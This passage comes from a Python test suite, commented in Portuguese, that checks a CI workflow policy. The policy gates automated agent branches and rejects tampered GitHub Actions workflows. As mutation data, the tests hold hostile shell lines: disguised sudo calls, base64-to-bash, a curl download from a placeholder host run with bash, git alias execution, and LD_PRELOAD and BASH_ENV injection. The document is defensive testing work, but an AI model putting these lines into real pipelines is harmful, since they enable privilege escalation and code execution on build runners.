    def rodar(r, sha, origem="pessoa"):
        antes = set(os.listdir("/tmp"))
        res = subprocess.run(["/bin/bash", "-c", passo["run"]], cwd=r, capture_output=True, text=True, timeout=60,
                             env={**amb_git, "SHA": sha, "ORIGEM": origem})
        sobra = [x for x in set(os.listdir("/tmp")) - antes if x.startswith("interpretador-")]
        return res, sobra

    try:
        r, conf = repo()
        blob_conf = git("rev-parse", f"{conf}:.github/ops/conferir_interpretador.sh", cwd=r)
        blob_branch = git("rev-parse", "HEAD:.github/ops/conferir_interpretador.sh", cwd=r)
        # o disco ainda diferente dos dois (adulterado depois do commit)
        open(os.path.join(r, ".github", "ops", "conferir_interpretador.sh"), "w").write(f'echo "SCRIPT-DO-DISCO"; touch "{marca}"\n')
        res, sobra = rodar(r, conf)
        check("28ª: roda o script do commit confiável, byte a byte (o objeto do commit confiável, não o da branch nem o do disco)",
              res.returncode == 0 and "SCRIPT-CONFIAVEL" in res.stdout and "SCRIPT-DA-BRANCH" not in res.stdout and "SCRIPT-DO-DISCO" not in res.stdout
              and f"(objeto {blob_conf})" in res.stdout and blob_conf != blob_branch and not os.path.exists(marca), res.stdout + res.stderr)
        check("28ª: a cópia temporária do script é apagada ao terminar", not sobra, str(sobra))
        for nome, sha in (("SHA vazio", ""), ("SHA curto", conf[:12]), ("SHA com outra coisa", conf + "; touch x"), ("SHA que não existe", "0" * 40),
                          ("SHA de um blob (não commit)", blob_conf)):
            res, _ = rodar(r, sha)
            check(f"28ª: {nome} → reprova sem executar nenhum script", res.returncode != 0 and "SCRIPT-" not in res.stdout and not os.path.exists(marca),
                  res.stdout + res.stderr)
        # implantação: o commit confiável sem o script
        r2, conf2 = repo(com_script_confiavel=False)
        open(os.path.join(r2, ".github", "ops", "conferir_interpretador.sh"), "w").write(f'echo "SCRIPT-DO-DISCO"; touch "{marca}"\n')
        res, _ = rodar(r2, conf2, origem="agente")
        check("28ª: commit confiável sem o script + branch do agente → reprova sem executar nada", res.returncode != 0 and "SCRIPT-" not in res.stdout
              and not os.path.exists(marca), res.stdout + res.stderr)
        res, _ = rodar(r2, conf2, origem="pessoa")
        blob_head = git("rev-parse", "HEAD:.github/ops/conferir_interpretador.sh", cwd=r2)
        check("28ª: implantação (PR de pessoa, commit confiável sem o script) → o script do COMMIT testado, pelo git, nunca o do disco",
              res.returncode == 0 and "SCRIPT-DA-BRANCH" in res.stdout and "SCRIPT-DO-DISCO" not in res.stdout and f"(objeto {blob_head})" in res.stdout
              and "::warning::" in res.stdout, res.stdout + res.stderr)
        # o script da branch roda (é o do commit testado) e grava a marca: a marca comprova qual arquivo rodou
        check("28ª: na implantação o que rodou foi o objeto do commit testado (a marca do script da branch existe; o do disco não rodou)", os.path.exists(marca))
    finally:
        shutil.rmtree(base, ignore_errors=True)


def mutacoes_28():
    """28ª etapa: cada mutação é aplicada a uma cópia carregada dos workflows reais e a política precisa reprovar."""
    import copy
    print("# 28ª etapa: mutações reais de A27-03 e A27-04")
    base = {f: load(f) for f in sorted(os.listdir(WF)) if f.endswith((".yml", ".yaml"))}
    check("mutações: os workflows reais passam na política nova (ponto de partida)",
          not problemas_portao(base["ci.yml"]["jobs"]) and not problemas_sudo(base) and not problemas_dinamicos(base["ci.yml"]) and not problemas_artefatos(base))

    def com(fn):
        w = copy.deepcopy(base)
        fn(w)
        return w

    def tipos(w):
        return w["ci.yml"]["jobs"]["tipos"]["steps"]

    def mover(st, nome_ou_id, depois_de_run):
        i = next(k for k, x in enumerate(st) if x.get("name") == nome_ou_id)
        passo = st.pop(i)
        j = next(k for k, x in enumerate(st) if run_de(x).strip() == depois_de_run)
        st.insert(j + 1, passo)
    def mover_para(st, nome, posicao):
        i = next(k for k, x in enumerate(st) if x.get("name") == nome)
        st.insert(posicao, st.pop(i))

    def interp(w, job="tipos"):
        return next(x for x in w["ci.yml"]["jobs"][job]["steps"] if x.get("name") == PASSO_INTERPRETADOR)

    def em_todos(fn):
        def f(w):
            for nj in CI_JOBS:
                fn(w["ci.yml"]["jobs"][nj]["steps"])
        return f
    portao = {
        "portão removido do tipos": lambda w: tipos(w).pop(2),
        "portão depois do typecheck": lambda w: mover(tipos(w), PASSO_PORTAO, "npm run typecheck"),
        "portão depois do lint": lambda w: mover(tipos(w), PASSO_PORTAO, "npm run lint"),
        "portão depois do interpretador": lambda w: mover_para(tipos(w), PASSO_PORTAO, 4),
        "script da branch antes do portão (npm run build)": lambda w: tipos(w).insert(2, {"run": "npm run build"}),
        "npm ci antes do portão": lambda w: tipos(w).insert(2, {"run": "npm ci --ignore-scripts --no-audit --no-fund"}),
        "node da branch antes do portão": lambda w: tipos(w).insert(1, {"run": "node scripts/qualquer.js"}),
        "setup-node antes do portão": lambda w: tipos(w).insert(2, copy.deepcopy(tipos(w)[5])),
        "volta ao disco removida do tipos": lambda w: tipos(w).pop(3),
        "portão do tipos diferente (sem reprovar o agente)": lambda w: tipos(w)[2].update(run=run_de(tipos(w)[2]).replace('[ "$AGENTE" = true ]', '[ "$AGENTE" = nunca ]', 1)),
        "portão duplicado": lambda w: tipos(w).insert(9, copy.deepcopy(tipos(w)[2])),
        # complemento da 28ª etapa: ordem e origem do interpretador
        "interpretador antes do portão (tipos)": lambda w: mover_para(tipos(w), PASSO_INTERPRETADOR, 1),
        "interpretador antes do portão em todos os jobs": em_todos(lambda st: st.insert(1, st.pop(next(k for k, x in enumerate(st) if x.get("name") == PASSO_INTERPRETADOR)))),
        "script do interpretador lido do disco da branch": lambda w: interp(w).update(run="bash .github/ops/conferir_interpretador.sh\n"),
        "passo antigo do A12-04 de volta logo depois do checkout": lambda w: tipos(w).insert(1, {"name": "Conferir o interpretador (A12-04)", "run": "bash .github/ops/conferir_interpretador.sh"}),
        "script do disco executado também, depois do confiável": lambda w: interp(w).update(run=interp(w)["run"] + "bash .github/ops/conferir_interpretador.sh\n"),
        "SHA do interpretador vindo do head do PR": lambda w: interp(w)["env"].update(SHA="${{ github.event.pull_request.head.sha }}"),
        "SHA do interpretador vindo do nome da branch": lambda w: interp(w)["env"].update(SHA="${{ github.head_ref }}"),
        "SHA do interpretador lido de arquivo da branch": lambda w: interp(w).update(run=interp(w)["run"].replace("set -euo pipefail\n", "set -euo pipefail\nSHA=$(cat .sha-confiavel)\n", 1)),
        "SHA do interpretador = HEAD (o commit testado)": lambda w: interp(w).update(run=interp(w)["run"].replace('FONTE="$SHA"', "FONTE=$(git rev-parse HEAD)", 1)),
        "sem conferir os bytes extraídos": lambda w: interp(w).update(run="\n".join(l for l in interp(w)["run"].split("\n") if "hash-object" not in l)),
        "implantação liberada também para o agente": lambda w: interp(w).update(run=interp(w)["run"].replace('[ "$ORIGEM" = pessoa ] || ', "", 1)),
        "interpretador de outro job adulterado (isolado)": lambda w: interp(w, "isolado").update(run=interp(w, "isolado")["run"].replace("--no-filters ", "", 1)),
        "código da branch antes do portão no guardioes-a14": lambda w: w["ci.yml"]["jobs"]["guardioes-a14"]["steps"].insert(1, {"run": "bash scripts/preparar.sh"}),
        "código da branch antes do portão no pg17": lambda w: w["ci.yml"]["jobs"]["pg17"]["steps"].insert(2, {"run": "$PY .github/ops/qualquer.py"}),
        "código da branch antes do portão no isolado (make)": lambda w: w["ci.yml"]["jobs"]["isolado"]["steps"].insert(1, {"run": "make preparar"}),
        "origem passa a executar arquivo da branch": em_todos(lambda st: st[1].update(run=run_de(st[1]) + "bash .github/ops/origem.sh\n")),
        "portão passa a executar arquivo da branch": em_todos(lambda st: st[2].update(run=run_de(st[2]) + "./tests/seguranca/preparar.sh\n")),
        "portão com SHA de variável da branch": em_todos(lambda st: st[2]["env"].update(SHA="${{ github.event.pull_request.head.sha }}")),
    }
    for nome, fn in portao.items():
        w = com(fn)
        check(f"A27-03 mutação reprova: {nome}", bool(problemas_portao(w["ci.yml"]["jobs"])))

    def no_pg17(linha):
        def fn(w):
            st = next(x for x in w["ci.yml"]["jobs"]["pg17"]["steps"] if "PostgreSQL 17.11" in x.get("name", ""))
            st["run"] = run_de(st) + "\n" + linha + "\n"
        return fn
    ruins = {
        "sudo -n bash -c (achado do auditor)": "/usr/bin/sudo -n bash -c 'npm run build'",
        "sudo -n /bin/bash -c": "/usr/bin/sudo -n /bin/bash -c 'id'",
        "sudo sem caminho": "sudo -n id",
        "sudo com env -i e shell": "/usr/bin/sudo -n /usr/bin/env -i /bin/sh -c id",
        "comando permitido com argumento a mais": '/usr/bin/sudo -n /usr/bin/chown -R root:root "$PGI" /etc',
        "comando permitido encadeado com ;": '/usr/bin/sudo -n /usr/bin/chmod -R go-w,a+rX "$PGI"; id',
        "comando permitido encadeado com &&": '/usr/bin/sudo -n /usr/bin/chmod -R go-w,a+rX "$PGI" && id',
        "comando permitido repetido": '/usr/bin/sudo -n /usr/bin/chown -R root:root "$PGI"',
        "sudo dentro de $( )": 'X="$(/usr/bin/sudo -n /usr/bin/id)"',
        "sudo por aspas partidas": '"su""do" -n id',
        "sudo com barra invertida": "s\\udo -n id",
        "sudo montado por variável": 'S=su; "${S}do" -n id',
        "sudo achado por command -v": '"$(command -v sudo)" -n id',
        "sudo via tee em pipe": 'echo x | /usr/bin/sudo -n /usr/bin/tee /etc/x',
        "doas": "doas id", "pkexec": "pkexec id", "su -c": "su -c id root", "runuser": "runuser -u root id",
        "setpriv": "setpriv --reuid=0 id", "nsenter": "nsenter -t 1 -m id", "chroot": "chroot / id",
    }
    for nome, linha in ruins.items():
        w = com(no_pg17(linha))
        check(f"A27-04 mutação de sudo reprova: {nome}", bool(problemas_sudo(w)) or bool(problemas_dinamicos(w["ci.yml"])))
    disfarces = {
        "eval": 'eval "$CMD"', "base64 | bash": "echo c3VkbyBpZA== | base64 -d | bash", "bash -c": "bash -c 'id'",
        "sh -c": "/bin/sh -c id", "comando por variável": 'X=$(echo odus | rev); $X -n id', "comando por variável entre aspas": '"$X" -n id',
        "escape octal": "printf '\\163udo'", "aspas ANSI-C": "$'\\x73udo' -n id", "substituição de processo": "bash <(echo id)",
        "source": "source /tmp/x.sh", "xargs": "echo id | xargs sh", "pipe para variável": "echo id | $SH",
        "comando por variável dentro de $( )": 'echo "$( $X id )"', "shell alternativo": None,
    }
    for nome, linha in disfarces.items():
        if linha is None:
            def fn(w):
                st = next(x for x in w["ci.yml"]["jobs"]["pg17"]["steps"] if "PostgreSQL 17.11" in x.get("name", ""))
                st["shell"] = "python"
            w = com(fn)
        else:
            w = com(no_pg17(linha))
        check(f"A27-04 mutação de execução disfarçada reprova: {nome}", bool(problemas_dinamicos(w["ci.yml"])) or bool(problemas_sudo(w)))
    bons = {"comando comum": "echo ok", "$PY como comando": "$PY -c 'print(1)'", "git": 'git rev-parse HEAD'}
    for nome, linha in bons.items():
        w = com(no_pg17(linha))
        check(f"A27-04 comando legítimo continua aceito: {nome}", not problemas_sudo(w) and not problemas_dinamicos(w["ci.yml"]),
              str(problemas_sudo(w) + problemas_dinamicos(w["ci.yml"])))

    def passo_em(job, passo, wf="ci.yml"):
        return lambda w: w[wf]["jobs"][job]["steps"].append(passo)
    artef = {
        "upload-artifact@v4 no isolado": passo_em("isolado", {"uses": "actions/upload-artifact@v4", "with": {"name": "x", "path": "."}}),
        "download-artifact por SHA no tipos": passo_em("tipos", {"uses": "actions/download-artifact@d3f86a106a0bac45b974a628896c90dbdf5c8093", "with": {"name": "x"}}),
        "maiúsculas (Actions/Upload-Artifact)": passo_em("pg17", {"uses": "Actions/Upload-Artifact@v4"}),
        "subação upload-artifact/merge": passo_em("pg17", {"uses": "actions/upload-artifact/merge@v4"}),
        "ação local (pode embrulhar upload)": passo_em("pg17", {"uses": "./.github/actions/sobe"}),
        "ação de contêiner": passo_em("pg17", {"uses": "docker://alpine:3"}),
        "workflow reutilizável": lambda w: w["ci.yml"]["jobs"].update(extra={"uses": "./.github/workflows/outro.yml"}),
        "gh run download": passo_em("pg17", {"run": "gh run download 1 -n x"}),
        "API de artefatos por curl": passo_em("pg17", {"run": 'curl -H "Authorization: Bearer $ACTIONS_RUNTIME_TOKEN" "$ACTIONS_RESULTS_URL"'}),
        "ops-autofix com artefato novo": passo_em("validar", {"uses": "actions/upload-artifact@ea165f8d65b6e75b540449e92b4886f43607fa02", "with": {"name": "outro"}}, "ops-autofix.yml"),
        "ops-autofix com versão trocada": lambda w: [x.update(uses="actions/upload-artifact@v4") for x in w["ops-autofix.yml"]["jobs"]["validar"]["steps"] if "upload-artifact" in str(x.get("uses", ""))],
        "artefato num workflow que não tinha": passo_em("reverter", {"uses": "actions/download-artifact@v4"}, "ops-rollback.yml"),
    }
    for nome, fn in artef.items():
        w = com(fn)
        check(f"A27-04 mutação de artefato reprova: {nome}", bool(problemas_artefatos(w)))
    check("A27-04: o cache de dependências do setup-node (cache: npm) não é tratado como artefato",
          not problemas_artefatos(base) and all((x.get("with") or {}).get("cache") == "npm" for j in base["ci.yml"]["jobs"].values()
                                                for x in j.get("steps", []) if "setup-node" in str(x.get("uses", ""))))
    # de ponta a ponta: a suíte inteira, numa cópia do repositório com o ci.yml adulterado no próprio arquivo, reprova
    import shutil
    import tempfile
    ponta = {
        "portão removido do tipos (arquivo)": ("A27-03", lambda t: t.replace(t[t.index("  tipos:"):t.index("  guardioes-base:")],
            re.sub(r"      - name: Guardiões vêm da main.*?(?=      - name: Testes da branch de volta)", "", t[t.index("  tipos:"):t.index("  guardioes-base:")], flags=re.S), 1)),
        "sudo -n bash -c no pg17 (arquivo)": ("A27-04: todo comando privilegiado", lambda t: t.replace(
            '/usr/bin/sudo -n /usr/bin/chown -R root:root "$PGI"', '/usr/bin/sudo -n /usr/bin/chown -R root:root "$PGI"\n          /usr/bin/sudo -n bash -c \'npm run build\'', 1)),
        "upload-artifact no isolado (arquivo)": ("A27-04: nenhum artefato", lambda t: t.replace(
            "      - name: PyYAML fixado (A10-09)", "      - uses: actions/upload-artifact@ea165f8d65b6e75b540449e92b4886f43607fa02\n        with:\n          name: x\n          path: .\n      - name: PyYAML fixado (A10-09)", 1)),
    }
    for nome, (marca, fn) in ponta.items():
        d = tempfile.mkdtemp(prefix="politica-wf28-")
        try:
            shutil.copytree(os.path.join(ROOT, ".github"), os.path.join(d, ".github"))
            shutil.copytree(os.path.join(ROOT, "tests", "seguranca"), os.path.join(d, "tests", "seguranca"))
            shutil.copy(os.path.abspath(__file__), os.path.join(d, "tests", "seguranca", "workflow_policy_test.py"))
            os.makedirs(os.path.join(d, "src", "components", "ui"))
            shutil.copy(os.path.join(ROOT, "src", "components", "ui", "time-ago.tsx"), os.path.join(d, "src", "components", "ui", "time-ago.tsx"))
            ci = os.path.join(d, ".github", "workflows", "ci.yml")
            t = open(ci, encoding="utf-8").read()
            t2 = fn(t)
            open(ci, "w", encoding="utf-8").write(t2)
            r = subprocess.run([sys.executable, os.path.join(d, "tests", "seguranca", "workflow_policy_test.py")], capture_output=True, text=True,
                               env={**os.environ, "NEXO_RAIZ_POLITICA": d, "NEXO_SEM_AUTOTESTE_POLITICA": "1"}, timeout=300)
            check(f"de ponta a ponta: {nome} → a suíte inteira reprova na verificação {marca}",
                  t2 != t and r.returncode != 0 and f"✗ {marca}" in r.stdout, r.stdout[-300:])
        finally:
            shutil.rmtree(d, ignore_errors=True)


def portao_arvore_29():
    """29ª etapa (A28-04): o texto aprovado do portão (o mesmo nos seis jobs) executado num repositório descartável. A
    área de confiança é comparada pelos registros da árvore do git: link simbólico, troca de modo, troca de tipo,
    caminho novo, conteúdo alterado, remoção e sujeira no disco fazem a branch do agente reprovar; link simbólico
    reprova também para pessoa; sem diferença o agente passa."""
    import shutil
    import tempfile
    print("# 29ª etapa (A28-04): o portão compara a árvore do git (texto aprovado executado)")
    base = tempfile.mkdtemp(prefix="portao29-")
    amb = {"PATH": "/usr/bin:/bin", "HOME": base, "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t", "GIT_COMMITTER_NAME": "t",
           "GIT_COMMITTER_EMAIL": "t@t", "GIT_CONFIG_NOSYSTEM": "1"}

    def git(*a, cwd):
        return subprocess.run(["git", "-c", "safe.directory=*", "-c", "commit.gpgsign=false", *a], cwd=cwd, capture_output=True, text=True,
                              env=amb, check=True).stdout.strip()

    def repo(mutacao=None, no_disco=None):
        r = tempfile.mkdtemp(prefix="r-", dir=base)
        git("init", "-q", "-b", "main", cwd=r)
        for c, t in (("tests/seguranca/a.py", "A = 1\n"), ("tests/seguranca/b.json", "{}\n"), (".github/ops/x.py", "X = 1\n"),
                     (".github/ops/y.sh", "echo y\n"), (".github/workflows/ci.yml", "name: t\n"), ("src/app.ts", "export {}\n")):
            os.makedirs(os.path.dirname(os.path.join(r, c)), exist_ok=True)
            open(os.path.join(r, c), "w").write(t)
        os.chmod(os.path.join(r, ".github/ops/y.sh"), 0o755)
        git("add", "-A", cwd=r)
        git("commit", "-qm", "main", cwd=r)
        ref = git("rev-parse", "HEAD", cwd=r)
        if mutacao:
            mutacao(r)
            git("add", "-A", cwd=r)
        git("commit", "-q", "--allow-empty", "-m", "branch", cwd=r)
        if no_disco:
            no_disco(r)
        return r, ref

    def rodar(r, ref, origem):
        saida = os.path.join(base, f"out-{os.path.basename(r)}-{origem}")
        open(saida, "w").close()
        # o caminho fixo da CI (/tmp/guardioes-da-branch, um runner novo por job) vira uma pasta própria de cada caso
        copia = os.path.join(base, f"branch-{os.path.basename(r)}-{origem}")
        run = PORTAO_RUN.replace("${{ steps.origem.outputs.origem }}", origem).replace("/tmp/guardioes-da-branch", copia)
        res = subprocess.run(["/bin/bash", "-c", run], cwd=r, capture_output=True, text=True, timeout=60, env={**amb, "SHA": ref, "GITHUB_OUTPUT": saida})
        return res.returncode, open(saida).read(), res.stdout + res.stderr

    def link(r):
        os.remove(os.path.join(r, "tests/seguranca/a.py"))
        os.symlink("../../src/app.ts", os.path.join(r, "tests/seguranca/a.py"))

    def link_pasta(r):
        shutil.rmtree(os.path.join(r, "tests/seguranca"))
        os.makedirs(os.path.join(r, "outra"), exist_ok=True)
        open(os.path.join(r, "outra", "a.py"), "w").write("A = 1\n")
        open(os.path.join(r, "outra", "b.json"), "w").write("{}\n")
        os.symlink("../outra", os.path.join(r, "tests/seguranca"))

    def modo(r):
        os.chmod(os.path.join(r, "tests/seguranca/a.py"), 0o755)

    def modo_tira(r):
        os.chmod(os.path.join(r, ".github/ops/y.sh"), 0o644)

    def tipo(r):
        os.remove(os.path.join(r, "tests/seguranca/b.json"))
        os.makedirs(os.path.join(r, "tests/seguranca/b.json"))
        open(os.path.join(r, "tests/seguranca/b.json", "c"), "w").write("{}\n")

    def novo(r):
        open(os.path.join(r, ".github/ops/novo.py"), "w").write("N = 1\n")

    def conteudo(r):
        open(os.path.join(r, ".github/ops/x.py"), "w").write("X = 2\n")

    def remove(r):
        os.remove(os.path.join(r, "tests/seguranca/b.json"))

    def disco_novo(r):
        open(os.path.join(r, "tests/seguranca/solto.py"), "w").write("S = 1\n")

    def disco_modificado(r):
        open(os.path.join(r, ".github/ops/x.py"), "w").write("X = 3\n")

    def disco_modo(r):
        os.chmod(os.path.join(r, ".github/ops/x.py"), 0o755)

    def disco_link(r):
        os.symlink("../../src/app.ts", os.path.join(r, ".github/ops/l.py"))
    try:
        r, ref = repo()
        rc, out, log = rodar(r, ref, "agente")
        check("29ª portão: sem diferença na área de confiança, a branch do agente passa (controle)", rc == 0 and "proprios=sim" not in out, log[-200:])
        casos = [("arquivo trocado por link simbólico", link, None, True), ("pasta da área de confiança trocada por link simbólico", link_pasta, None, True),
                 ("modo 100644 → 100755", modo, None, False), ("modo 100755 → 100644", modo_tira, None, False),
                 ("tipo de entrada trocado (arquivo → pasta)", tipo, None, False), ("caminho novo inesperado", novo, None, False),
                 ("conteúdo alterado", conteudo, None, False), ("elemento removido", remove, None, False),
                 ("arquivo solto no disco (não está no commit)", None, disco_novo, False), ("arquivo modificado no disco", None, disco_modificado, False),
                 ("modo trocado só no disco", None, disco_modo, False), ("link simbólico só no disco", None, disco_link, True)]
        for nome, mut, disco, link_ in casos:
            r, ref = repo(mut, disco)
            rc_a, out_a, log_a = rodar(r, ref, "agente")
            check(f"29ª portão: {nome} → a branch do agente reprova", rc_a != 0, log_a[-200:])
            r, ref = repo(mut, disco)
            rc_p, out_p, log_p = rodar(r, ref, "pessoa")
            if link_:
                check(f"29ª portão: {nome} → reprova também para PR de pessoa", rc_p != 0 and "link simbólico" in log_p, log_p[-200:])
            else:
                check(f"29ª portão: {nome} → PR de pessoa segue com os guardiões da main e os da branch (proprios=sim)", rc_p == 0 and "proprios=sim" in out_p, log_p[-200:])
    finally:
        shutil.rmtree(base, ignore_errors=True)


def mutacoes_29():
    """29ª etapa: cada família de contorno da 28ª auditoria (A28-01, A28-02), aplicada a uma cópia dos workflows reais,
    reprova; os workflows reais passam."""
    import copy
    print("# 29ª etapa: mutações de A28-01 (execução e sudo) e A28-02 (origem, portão, checkout, env)")
    base = {f: load(f) for f in sorted(os.listdir(WF)) if f.endswith((".yml", ".yaml"))}

    def problemas(w):
        return (problemas_portao(w["ci.yml"]["jobs"]) + problemas_sudo(w) + problemas_dinamicos(w["ci.yml"]) + problemas_artefatos(w)
                + problemas_estrutura(w) + problemas_execucao_ci(w["ci.yml"]) + problemas_manifesto(w))
    check("29ª: os workflows reais passam em todas as regras (ponto de partida)", not problemas(base), str(problemas(base))[:300])

    def com(fn):
        w = copy.deepcopy(base)
        fn(w)
        return w

    def passo(job, nome_parte):
        return lambda w: next(x for x in w["ci.yml"]["jobs"][job]["steps"] if nome_parte in str(x.get("name") or x.get("run") or ""))

    def linha_no(job, nome_parte, linha):
        def fn(w):
            x = passo(job, nome_parte)(w)
            x["run"] = run_de(x) + "\n" + linha + "\n"
        return fn

    def em_todos(fn):
        def f(w):
            for nj in CI_JOBS:
                fn(w["ci.yml"]["jobs"][nj])
        return f
    pg = ("pg17", "PostgreSQL 17.11")
    a2801 = {
        "defaults.run.shell com sudo no workflow": lambda w: w["ci.yml"].update(defaults={"run": {"shell": "/usr/bin/sudo -n /usr/bin/bash -e {0}"}}),
        "defaults.run.shell com sudo no job": lambda w: w["ci.yml"]["jobs"]["pg17"].update(defaults={"run": {"shell": "/usr/bin/sudo -n /usr/bin/bash -e {0}"}}),
        "defaults.run (working-directory) no job": lambda w: w["ci.yml"]["jobs"]["tipos"].update(defaults={"run": {"working-directory": "src"}}),
        "defaults no ops-rollback (outro workflow)": lambda w: w["ops-rollback.yml"].update(defaults={"run": {"shell": "/usr/bin/sudo -n /usr/bin/bash -e {0}"}}),
        "container privilegiado": lambda w: w["ci.yml"]["jobs"]["pg17"].update(container={"image": "ubuntu", "options": "--privileged"}),
        "services": lambda w: w["ci.yml"]["jobs"]["isolado"].update(services={"db": {"image": "postgres", "options": "--privileged"}}),
        "shell do passo com sudo": lambda w: passo(*pg)(w).update(shell="/usr/bin/sudo -n /usr/bin/bash -e {0}"),
        "sudo montado por variáveis no ci.yml": linha_no(*pg, "X=s; Y=udo; $X$Y -n id"),
        "sudo montado por variáveis no ops-rollback": lambda w: w["ops-rollback.yml"]["jobs"]["reverter"]["steps"][-1].update(
            run=run_de(w["ops-rollback.yml"]["jobs"]["reverter"]["steps"][-1]) + "\nX=s; Y=udo; $X$Y -n id\n"),
        "passo novo no ops-autofix": lambda w: w["ops-autofix.yml"]["jobs"]["validar"]["steps"].insert(1, {"run": "echo oi"}),
        "node -e": linha_no(*pg, "node -e 'require(\"child_process\").execSync(\"s\"+\"udo -n id\")'"),
        "$PY -c novo": linha_no(*pg, "$PY -c 'import os; os.system(\"s\"+\"udo -n id\")'"),
        "bash -c": linha_no(*pg, "bash -c 'id'"), "sh -c": linha_no(*pg, "sh -c id"), "dash -c": linha_no(*pg, "dash -c id"),
        "printf para arquivo e bash do arquivo": linha_no(*pg, "printf '%s%s -n id' s udo > /tmp/f; bash /tmp/f"),
        "command -p com comando montado": linha_no(*pg, "command -p $(printf %s s u d o) -n id"),
        "alias do git": linha_no(*pg, "git -c alias.x='!id' x"),
        "git config alias": linha_no(*pg, "git config alias.y '!id'; git y"),
        "curl e bash de arquivo baixado": linha_no(*pg, "/usr/bin/curl -fsSL https://exemplo.invalid/y -o /tmp/y && bash /tmp/y"),
        "pipeline para bash": linha_no(*pg, "echo id | bash"),
        "wrapper timeout": linha_no(*pg, "timeout 5 bash /tmp/y"),
        "wrapper env": linha_no(*pg, "env bash /tmp/y"),
        "xargs": linha_no(*pg, "echo id | xargs sh"),
        "arquivo da branch por caminho relativo": linha_no(*pg, "./scripts/preparar.sh"),
        "arquivo criado na execução por caminho absoluto": linha_no(*pg, "/tmp/preparar"),
        "comando fora da lista (perl)": linha_no(*pg, "perl -e 'system(\"id\")'"),
        "comando fora da lista (make)": linha_no(*pg, "make preparar"),
        "execução aprovada com argumento a mais": linha_no(*pg, 'bash .github/ops/pg17/rodar.sh "$PGI/node_modules" "$PGI/node" --extra'),
        "execução aprovada movida para outro job": linha_no("tipos", "npm run lint", "npm run typecheck && node .github/ops/pg17/ligar.mjs x"),
        "gravação em GITHUB_ENV": linha_no(*pg, 'echo "BASH_ENV=/tmp/x" >> "$GITHUB_ENV"'),
        "gravação em GITHUB_PATH": linha_no(*pg, 'echo "/tmp" >> "$GITHUB_PATH"'),
    }
    for nome, fn in a2801.items():
        w = com(fn)
        check(f"A28-01 mutação reprova: {nome}", bool(problemas(w)))

    def origem_sempre_pessoa(j):
        o = j["steps"][1]
        o["run"] = o["run"].replace('ORIGEM=pessoa; case "$REF" in autofix/*|revert/*) ORIGEM=agente ;; esac', "ORIGEM=pessoa")
    a2802 = {
        "origem sempre pessoa (em todos os jobs)": em_todos(origem_sempre_pessoa),
        "checkout com outro ref": em_todos(lambda j: j["steps"][0]["with"].update(ref="${{ github.event.pull_request.head.sha }}")),
        "checkout de outro repositório": em_todos(lambda j: j["steps"][0]["with"].update(repository="outra/conta")),
        "checkout com credencial salva": em_todos(lambda j: j["steps"][0]["with"].update({"persist-credentials": True})),
        "SHA do portão vindo do head do PR": em_todos(lambda j: j["steps"][2]["env"].update(SHA="${{ github.event.pull_request.head.sha }}")),
        "SHA do portão lido de arquivo da branch": em_todos(lambda j: j["steps"][2].update(run=j["steps"][2]["run"].replace("set -euo pipefail\n", "set -euo pipefail\nSHA=$(cat .sha)\n", 1))),
        "SHA da origem = HEAD (o commit testado)": em_todos(lambda j: j["steps"][1].update(run=j["steps"][1]["run"].replace("pull_request) SHA=$(git rev-parse HEAD^1) ;;", "pull_request) SHA=$(git rev-parse HEAD) ;;"))),
        "portão diferente do aprovado (sem conferir links)": em_todos(lambda j: j["steps"][2].update(run=j["steps"][2]["run"].replace("-type l -print -quit", "-type x -print -quit"))),
        "BASH_ENV no workflow": lambda w: w["ci.yml"]["env"].update(BASH_ENV=".github/ops/x.sh"),
        "GIT_CONFIG_GLOBAL no job": lambda w: w["ci.yml"]["jobs"]["tipos"].update(env={"GIT_CONFIG_GLOBAL": ".github/ops/gitconfig"}),
        "GIT_EXEC_PATH num passo": lambda w: w["ci.yml"]["jobs"]["tipos"]["steps"][1].update(env={"GIT_EXEC_PATH": "tests/seguranca"}),
        "NODE_OPTIONS num passo": lambda w: passo("tipos", "npm run lint")(w) if False else w["ci.yml"]["jobs"]["tipos"]["steps"][-1].update(env={"NODE_OPTIONS": "--require ./x.js"}),
        "LD_PRELOAD no workflow": lambda w: w["ci.yml"]["env"].update(LD_PRELOAD="/tmp/x.so"),
        "BASH_ENV num workflow ops": lambda w: w["ops-publicar.yml"]["env"].update(BASH_ENV="/tmp/x"),
        "variável comum nova no env do passo do portão": em_todos(lambda j: j["steps"][2]["env"].update(EXTRA="1")),
        "variável nova no env do workflow": lambda w: w["ci.yml"]["env"].update(EXTRA="1"),
        "runs-on self-hosted": lambda w: w["ci.yml"]["jobs"]["isolado"].update({"runs-on": "self-hosted"}),
        "estrutura nova no job (strategy)": lambda w: w["ci.yml"]["jobs"]["tipos"].update(strategy={"matrix": {"x": [1]}}),
        "chave nova no topo (concurrency)": lambda w: w["ci.yml"].update(concurrency={"group": "x"}),
    }
    for nome, fn in a2802.items():
        w = com(fn)
        check(f"A28-02 mutação reprova: {nome}", bool(problemas(w)))
    # de ponta a ponta: a suíte inteira, com o workflow adulterado no próprio arquivo, reprova
    import shutil
    import tempfile
    ponta = {
        "defaults.run.shell com sudo no workflow (arquivo ci.yml)": ("ci.yml", "A28-02: estrutura", lambda t: t.replace("\njobs:\n", "\ndefaults:\n  run:\n    shell: /usr/bin/sudo -n /usr/bin/bash -e {0}\njobs:\n", 1)),
        "origem sempre pessoa (arquivo ci.yml)": ("ci.yml", "A27-03", lambda t: t.replace('ORIGEM=pessoa; case "$REF" in autofix/*|revert/*) ORIGEM=agente ;; esac', "ORIGEM=pessoa")),
        "BASH_ENV no env do workflow (arquivo ci.yml)": ("ci.yml", "A28-02: estrutura", lambda t: t.replace("\n  PY: /usr/bin/python3 -I -B -X pycache_prefix=/dev/null/sem-bytecode\n", "\n  PY: /usr/bin/python3 -I -B -X pycache_prefix=/dev/null/sem-bytecode\n  BASH_ENV: .github/ops/x.sh\n", 1)),
        "sudo montado por variáveis (arquivo ops-rollback.yml)": ("ops-rollback.yml", "A28-01/A28-02: os cinco workflows", lambda t: t.replace("        run: |\n", "        run: |\n          X=s; Y=udo; $X$Y -n id\n", 1)),
    }
    for nome, (arq, marca, fn) in ponta.items():
        d = tempfile.mkdtemp(prefix="politica-wf29-")
        try:
            shutil.copytree(os.path.join(ROOT, ".github"), os.path.join(d, ".github"))
            shutil.copytree(os.path.join(ROOT, "tests", "seguranca"), os.path.join(d, "tests", "seguranca"))
            shutil.copy(os.path.abspath(__file__), os.path.join(d, "tests", "seguranca", "workflow_policy_test.py"))
            os.makedirs(os.path.join(d, "src", "components", "ui"))
